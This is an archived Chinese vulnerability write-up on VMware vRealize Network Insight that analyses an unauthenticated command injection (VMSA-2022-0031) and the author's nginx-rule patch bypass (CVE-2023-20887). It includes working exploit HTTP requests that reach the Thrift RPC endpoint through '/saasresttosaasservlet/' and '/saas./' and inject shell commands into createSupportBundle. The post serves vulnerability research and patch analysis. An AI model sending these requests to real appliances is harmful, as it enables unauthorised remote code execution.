---
title: VMware VRealize Network Insight 命令注入和目录穿越及补丁绕过 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/vmware-vrealize-network-insight-command-inject-and-directory-traversal
published_at: '2023-06-08'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- vRNI
- Java
- RCE
summary: 本文分为两部分，前半部分主要是对VMSA-2022-0031的分析，后半部分是我挖的补丁绕过，官方公告是VMSA-2023-0012。
license: 版权归原作者所有
content_hash: sha256:2df7abb42e5de3e17f56badfdde0a14a2e225b38c232b33df656dd2829a4ae02
---

> **原文标题**：VMware VRealize Network Insight 命令注入和目录穿越及补丁绕过 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/vmware-vrealize-network-insight-command-inject-and-directory-traversal>
> **发布日期**：2023-06-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# VMware VRealize Network Insight 命令注入和目录穿越及补丁绕过

本文分为两部分，前半部分主要是对VMSA-2022-0031的分析，后半部分是我挖的补丁绕过，官方公告是VMSA-2023-0012。

Y4er2023年6月8日4 分钟阅读

[#vRNI](/tags/vRNI/)[#Java](/tags/Java/)[#RCE](/tags/RCE/)

文章目录

[VMSA-2022-0031](#vmsa-2022-0031)[前言](#前言)[环境搭建](#环境搭建)[补丁比对](#补丁比对)[未授权命令注入](#未授权命令注入)[目录穿越](#目录穿越)[总结](#总结)[VMSA-2023-0012](#vmsa-2023-0012)

首发先知 <https://xz.aliyun.com/t/12608>

本文分为两部分，前半部分主要是对VMSA-2022-0031的分析，后半部分是我挖的补丁绕过，官方公告是VMSA-2023-0012。

## VMSA-2022-0031

### 前言

<https://www.vmware.com/security/advisories/VMSA-2022-0031.html>

爆了两个洞，一个未授权命令注入，一个目录穿越。

### 环境搭建

参考 <https://blog.csdn.net/x_idea/article/details/124294823>

需要部署platform和collector两台机器

### 补丁比对

目录穿越

![image.png](./images/01.webp)

com.vnera.SaasListener.ServiceThriftListener.ServiceImpl#downloadFile

命令注入

![image.png](./images/02.webp)

com.vnera.common.utils.ScriptUtils#evictPublishedSupportBundles

### 未授权命令注入

com.vnera.common.utils.ScriptUtils#evictPublishedSupportBundles

![image.png](./images/03.webp)

拼接命令，向上回溯调用

![image.png](./images/04.webp)

com.vnera.SaasListener.ServiceThriftListener.ServiceImpl#createSupportBundle

![image.png](./images/05.webp)

nodeId可控，继续向上回溯

![image.png](./images/06.webp)

找到`com.vnera.restapilayer.ManagementResource#createSupportBundles`

![image.png](./images/07.webp)

这个函数对应的路由为`/support-bundle`需要授权，在他里面确实调用了createSupportBundles函数

![image.png](./images/08.webp)

根据官方通告说的命令注入不需要授权，猜测自己找错方向了。

于是仔细看了看这个函数，发现了这三行代码

```
THttpClient transport = this.saaSCommunicationHelper.getSaasClientForNode((NodeInfo)nodesById.get(nodeId));
RestToSaasCommunication.Client client = this.getClient(transport);
Result result = client.createSupportBundle(Integer.toString(customerId), nodeId, request.getRequestId(), evictions.get(nodeId));
```

通告Google发现是thrift相关的东西，thrift是rpc调用，搜了几篇文章看了看

<https://juejin.cn/post/6844903622380093447>

发现这玩意客户端和服务端可以分开监听，但是不知道具体怎么传输的，于是在机器上用tcpdump抓包所有网卡，找到路由`/support-bundle`对应的功能点点了点

![image.png](./images/09.webp)

发现在点击`创建支持包`这个功能点之后

![image.png](./images/10.webp)

有一条http请求是对`resttosaasservlet`路由的调用，端口为9090，而这个路由就是thrift的rpc服务。于是尝试怎么触发这个路由。

看了下nginx配置文件

```nginx
upstream lbrest {
    server 127.0.0.1:8080;
}
server {
    listen 443 ssl http2;
    server_tokens off;

    root /usr/share/nginx/www;
    index index.html index.htm;
    ...省略...
    location /api {
        rewrite ^/api/(.*)$ /$1 break;
        proxy_pass http://lbrest;
        proxy_redirect off;
        proxy_buffering off;
        proxy_set_header        Host            $host;
        proxy_set_header        X-Real-IP       $remote_addr;
        proxy_set_header        X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header        X-Http-Scheme   $scheme;
    }
    ...省略...
    location = /saasresttosaasservlet {
        allow 127.0.0.1;
        deny all;
        rewrite ^/saas(.*)$ /$1 break;
        proxy_pass http://127.0.0.1:9090;
        proxy_redirect off;
        proxy_buffering off;
        proxy_set_header        Host            $host;
        proxy_set_header        X-Real-IP       $remote_addr;
        proxy_set_header        X-Forwarded-For $proxy_add_x_forwarded_for;
    }
    location = /saasfedpeertosaasservlet {
        rewrite ^/saas(.*)$ /$1 break;
        proxy_pass http://127.0.0.1:9090;
        proxy_redirect off;
        proxy_buffering off;
        proxy_set_header        Host            $host;
        proxy_set_header        X-Real-IP       $remote_addr;
        proxy_set_header        X-Forwarded-For $proxy_add_x_forwarded_for;
    }
    location = /saassaastofedpeerservlet {
        rewrite ^/saas(.*)$ /$1 break;
        proxy_pass http://127.0.0.1:9090;
        proxy_redirect off;
        proxy_buffering off;
        proxy_set_header        Host            $host;
        proxy_set_header        X-Real-IP       $remote_addr;
        proxy_set_header        X-Forwarded-For $proxy_add_x_forwarded_for;
    }
    location /saas {
        rewrite ^/saas(.*)$ /$1 break;
        proxy_pass http://127.0.0.1:9090;
        proxy_redirect off;
        proxy_buffering off;
        proxy_set_header        Host            $host;
        proxy_set_header        X-Real-IP       $remote_addr;
        proxy_set_header        X-Forwarded-For $proxy_add_x_forwarded_for;
    }
}
```

发现443转发到8080端口，`/saasxxx`相关的转发到9090端口，并重写url为`/xxx`，其中`/saasresttosaasservlet`路由重写为`resttosaasservlet`，对上了wireshark的抓包信息。

nginx配置了这个路由只允许127.0.0.1访问，但是可以绕过，因为用的是`location = /saasresttosaasservlet`，表示当url等于`/saasresttosaasservlet`时才会匹配上这个规则，我们可以用`/saasresttosaasservlet/`绕过

如图

![image.png](./images/11.webp)

![image.png](./images/12.webp)

然后发现补丁中确实对这个进行了处理

![image.png](./images/13.webp)

说明我们找对了地方。

接下来就是构造thrift的协议请求包了，这个地方不说了，一边调试一边构造就可以了。最后构造出来exp如图

![image.png](./images/14.webp)

```http
POST /saasresttosaasservlet/ HTTP/2
Host: 192.168.1.155
Content-Type: application/x-thrift
Accept: application/x-thrift
User-Agent: Java/THttpClient/HC
Content-Length: 93
Accept-Encoding: gzip,deflate

[1,"createSupportBundle",1,1,{"1":{"str":"10000"},"2":{"str":"*.tar.gz;touch /tmp/aaa;ls "}}]
```

thrift协议规范限制body中不能有空格或者换行符等，构造时注意。

合影留念

![image.png](./images/15.webp)

### 目录穿越

![image.png](./images/16.webp)

简单看看应该一样的，不写了。

### 总结

由于nginx配置不当和拼接命令导致的rce，用了thrift做rpc。

## VMSA-2023-0012

Aria Operations for Networks Command Injection Vulnerability (CVE-2023-20887) 是对nginx规则的绕过

![image.png](./images/17.webp)

上面的漏洞补丁放宽正则禁止了/saasresttosaasservlet路由，但是下面还有一个location块

```
location /saas {
    rewrite ^/saas(.*)$ /$1 break;
    proxy_pass http://127.0.0.1:9090;
    proxy_redirect off;
    proxy_buffering off;
    proxy_set_header        Host            $host;
    proxy_set_header        X-Real-IP       $remote_addr;
    proxy_set_header        X-Forwarded-For $proxy_add_x_forwarded_for;
}
```

所以可以绕过

```http
POST /saas./resttosaasservlet HTTP/2
Host: 192.168.1.155
User-Agent: Java/THttpClient/HC
Accept: application/x-thrift
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 43

[1,"getSystemInfo",1,1,{"1":{"i32":10000}}]
```

![image.png](./images/18.webp)

rce同样用createSupportBundle函数，这个命令注入没修。

```
POST /saas./resttosaasservlet HTTP/2
Host: 192.168.1.155
User-Agent: Java/THttpClient/HC
Accept: application/x-thrift
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 118

[1,"createSupportBundle",1,1,{"1":{"str":"10000"},"2":{"str":"*.tar.gz;touch /tmp/asdasd;ls "},"4":{"lst":["str",0]}}]
```

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**CVE-2023-3224 Nuxt dev mode rce**](/posts/cve-2023-3224-nuxt-dev-mode-rce/)

[下一篇 →**Nacos Hessian 反序列化 RCE**](/posts/nacos-hessian-rce/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年6月8日4 分钟阅读

## [Nacos Hessian 反序列化 RCE](/posts/nacos-hessian-rce/)

漏洞概述 由于7848端口采用hessian协议传输数据，反序列化未设置白名单导致存在RCE漏洞。

[#nacos](/tags/nacos/)[#Java](/tags/Java/)[#RCE](/tags/RCE/)

[→](/posts/nacos-hessian-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月12日3 分钟阅读

## [VMware vROPS RCE of java bean](/posts/vmware-vrops-rce-of-java-bean/)

前言 这个漏洞是看了mrme的文章之后 顺手看了看vROPS，发现也存在这个漏洞，于是有此文，漏洞比较简单，下面简单写一下。这是一个授权后的RCE漏洞。

[#Java](/tags/Java/)[#bean](/tags/bean/)[#RCE](/tags/RCE/)[#vROPS](/tags/vROPS/)

[→](/posts/vmware-vrops-rce-of-java-bean/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月12日4 分钟阅读

## [VMware vROPS 文件读取到反序列化RCE](/posts/vmware-vrops-fileread-to-rce/)

配置调试 修改/opt/vmware/etc/vmware-vcops-firewall.conf配置文件，修改加上自己的端口然后vmware-vcops-firewall restart开防火墙。

[#vROPS](/tags/vROPS/)[#RCE](/tags/RCE/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#Java](/tags/Java/)

[→](/posts/vmware-vrops-fileread-to-rce/)
